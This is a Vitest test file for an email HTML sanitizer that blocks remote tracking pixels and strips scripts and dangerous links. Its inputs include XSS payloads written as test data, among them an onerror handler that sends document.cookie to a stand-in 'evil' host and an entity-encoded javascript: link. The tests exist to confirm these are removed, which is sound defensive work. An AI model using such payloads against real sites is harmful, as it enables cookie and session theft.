import { describe, expect, it } from "vitest";
import { sanitizeMailHtml } from "../src/mail/sanitize-html";

describe("sanitizeMailHtml", () => {
  it("拦截 data-src 在前的远程追踪像素", () => {
    const r = sanitizeMailHtml('<img data-src="x" src="https://t.example/p.gif">');
    expect(r.hasRemoteImages).toBe(true);
    expect(r.html).toBe('<img data-blocked-src="https://t.example/p.gif">');
  });

  it("把 <image> 当作 <img> 处理并拦截", () => {
    const r = sanitizeMailHtml('<image src="https://t.example/p.gif">');
    expect(r.hasRemoteImages).toBe(true);
    expect(r.html).not.toMatch(/\ssrc=/);
  });

  it("剥离以 / 分隔的事件处理器", () => {
    const r = sanitizeMailHtml(`<img src="x"/onerror="fetch('//evil?'+document.cookie)">`);
    expect(r.html).not.toContain("onerror");
    expect(r.html).not.toContain("fetch");
  });

  it("剥离脚本、实体编码的 javascript: 链接与 CSS url()", () => {
    const r = sanitizeMailHtml(
      '<p style="background:url(https://t.example/x)">hi</p><a href="java&#x73;cript:alert(1)">x</a><script>alert(1)</script><svg><script>alert(2)</script></svg>',
    );
    expect(r.html).toBe('<p>hi</p><a target="_blank" rel="noopener noreferrer">x</a>');
  });

  it("允许放行时保留远程图片并为协议相对地址补全 https", () => {
    const r = sanitizeMailHtml('<img src="//cdn.example/a.png" alt="logo">', {
      allowRemoteImages: true,
    });
    expect(r.html).toBe('<img src="https://cdn.example/a.png" alt="logo">');
  });

  it("保留常见排版、转义文本与查询串中的 &", () => {
    const r = sanitizeMailHtml(
      '<table width="100%"><tr><td bgcolor="#fff">a &lt; b <b>c</b></td></tr></table><a href="https://x.example/?a=1&amp;b=2">l</a> 1 < 2',
    );
    expect(r.html).toBe(
      '<table width="100%"><tr><td bgcolor="#fff">a &lt; b <b>c</b></td></tr></table><a href="https://x.example/?a=1&amp;b=2" target="_blank" rel="noopener noreferrer">l</a> 1 &lt; 2',
    );
  });

  it("未闭合的标签与注释被丢弃", () => {
    expect(sanitizeMailHtml("ok<!-- <img src=https://t/x> -->").html).toBe("ok");
    expect(sanitizeMailHtml('ok<img src="https://t/x').html).toBe("ok");
  });

  it("提取远程图片元信息并忽略 data/cid 内联图片", () => {
    const r = sanitizeMailHtml(
      [
        '<img alt="Order &amp; Banner" width="600px" height="200" src="//cdn.example/banner.png">',
        '<img src="https://track.example/pixel.gif?id=1" width="1" height="1">',
        '<img src="https://cdn.example/responsive.jpg" width="100%" alt="   ">',
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="inline">',
        '<img src="cid:logo@example.com" alt="cid">',
      ].join(""),
    );
    expect(r.hasRemoteImages).toBe(true);
    expect(r.remoteImages).toEqual([
      {
        url: "https://cdn.example/banner.png",
        alt: "Order & Banner",
        width: 600,
        height: 200,
        hidden: false,
      },
      {
        url: "https://track.example/pixel.gif?id=1",
        alt: null,
        width: 1,
        height: 1,
        hidden: false,
      },
      {
        url: "https://cdn.example/responsive.jpg",
        alt: null,
        width: null,
        height: null,
        hidden: false,
      },
    ]);
  });

  it("识别内联 style 中的追踪像素尺寸与隐藏样式", () => {
    const r = sanitizeMailHtml(
      [
        '<img src="https://track.example/s.gif" style="width: 1px !important; height: 1px; display: none;">',
        '<img src="https://track.example/v.gif" style="visibility: hidden">',
        '<img src="https://track.example/o.gif" style="opacity: 0.0">',
      ].join(""),
    );
    expect(r.remoteImages).toEqual([
      { url: "https://track.example/s.gif", alt: null, width: 1, height: 1, hidden: true },
      { url: "https://track.example/v.gif", alt: null, width: null, height: null, hidden: true },
      { url: "https://track.example/o.gif", alt: null, width: null, height: null, hidden: true },
    ]);
  });
});
